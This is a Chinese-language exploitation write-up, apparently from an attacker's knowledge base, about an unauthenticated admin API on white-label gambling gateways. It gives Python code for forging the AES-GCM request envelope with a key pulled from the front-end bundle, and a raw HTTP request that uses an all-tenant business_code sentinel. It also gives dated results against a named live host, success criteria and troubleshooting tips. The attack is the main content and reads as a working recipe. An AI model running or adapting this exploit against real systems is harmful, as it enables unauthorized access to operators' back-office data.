# 白标博彩网关 /admin-api/v1/common/options 无会话未授权读后台通道字典（实测稿）

## 0. 一句话
后台管理前缀 `/admin-api` 下有一类「配置字典」接口在认证之前就放行：只要能用前端硬编码 AES-256-GCM
密钥封包，并给一个 `business_code` 头，就能读出后台的支付通道/提现通道字典；`business_code=99999999`
是全租户聚合哨兵。

## 1. 前置条件
- 目标为「AES-256-GCM `aes_data` 信封 + business_code 租户头」的白标博彩网关（同 #687/#692/#666 家族）。
- 已从前台 bundle（`/js/app.<hash>.js` 字符串表）取出 32 字节 AES 密钥。
- 业务头：`Content-Type: application/json`、`business: hg-admin`、`source: pc`、`version: 1.0.0`。
- **不发送 `authorization_jwt`**。
- 入口：`admin.<domain>` 不可达时用同源替代入口 `h5.<domain>` / `www.` / `api.`。

## 2. 信封
```python
import base64, json, os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY = b"<AES_KEY_FROM_BUNDLE>"

def enc(obj):
    iv = os.urandom(12)
    ct = AESGCM(KEY).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.urlsafe_b64encode(iv + ct).decode().rstrip("=")

def dec(s):
    raw = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(KEY).decrypt(raw[:12], raw[12:], None))
```

## 3. 原始请求（全租户聚合）
```
POST /admin-api/v1/common/options HTTP/1.1
Host: h5.usdt-prod.com
Content-Type: application/json
business: hg-admin
source: pc
version: 1.0.0
business_code: 99999999

{"aes_data": "<enc({\"keys\":[\"recharge\",\"withdraw\"]})>"}
```

响应：
```
HTTP/1.1 200 OK
{"code":200,"message":"success","data":{"aes_data":"<base64url>"}}
```

解密 `data.aes_data`：
```json
{"options":{
  "recharge":[{"value":7,"text":"AliPay"}, ..., {"value":-1,"text":"首页"}],
  "withdraw":[{"value":1,"text":"USDT"}, ..., {"value":-1,"text":"首页"}]
}}
```

## 4. 实测数据（2026-11-04，h5.usdt-prod.com）
- `business_code: 99999999`（聚合）：
  - recharge（14）：AliPay、BoBiPay、GlobalPay、A88Pay、OKPay、WechatPay、ZhiChong、USDT、
    KDPay、QQPay、E-CNY、ChinaBank、HKPay (+ 首页)
  - withdraw（15）：USDT、ZhiChong、OKPay、808、BoBiPay、GlobalPay、A88Pay、AllPay、HKPay、
    CGPay、ChinaBank、AliPay、KDPay (+ 首页)
- 单租户：
  - `business_code: 30001001` → recharge=[首页, OKPay, ZhiChong, USDT]
  - `business_code: 50001001` → recharge=[首页, ZhiChong]
  - `business_code: 90001001` → recharge=[首页, USDT]
  ⇒ 不同租户给出不同通道子集，证明是按 business_code 读各自后台配置。
- 对照：同请求**不带 `business_code` 头** → `HTTP 200 {"code":500,"message":"Rpc header data err"}`
  ⇒ 该头就是租户开关，缺了就走不通 rpc 转发。
- `optionsString` 接口与 `options` 同法，keys 相同，返回拼接好的展示字符串。

## 5. 判据
- 成立：HTTP 200 + `code:200` + `data.aes_data` 能解出 `options.recharge` / `options.withdraw`。
- 不成立：`code:401`/`402`、`Request forbid`、404（不是该网关）。

## 6. 失败常见原因
1. 发了 `authorization_jwt`（哪怕空串以外的任意值）→ 402。
2. 漏了 `business_code` 头 → `Rpc header data err`。
3. 密钥取自其他站点 / 取错常量 → AES-GCM MAC 校验失败。
4. `business` 头值与前端默认值不一致 → `Request forbid` 或 value 为空。
5. 目标不是同款网关 → `/admin-api/v1/common/*` 404；先确认首页 SPA 与 `/common-api` `/game-api-mic` 前缀族是否存在。

## 7. 与既有条目的关系 / 边界
- kb #687 记录 `/admin-api/user/getOneDetail → 401`、`/admin-api/v1/* → 404`；本条证明该结论**只对部分路径成立**，
  至少 `/admin-api/v1/common/options` 与 `optionsString` 是认证前放行的。不要把 `admin-api` 前缀整体判死。
- 泄露内容为后台运维配置字典（第三方支付/提现供应商清单 + 各租户启用子集），属后台信息泄露，
  **不等同于后台权限**；订单/用户/写类 admin-api 路径需另行验证。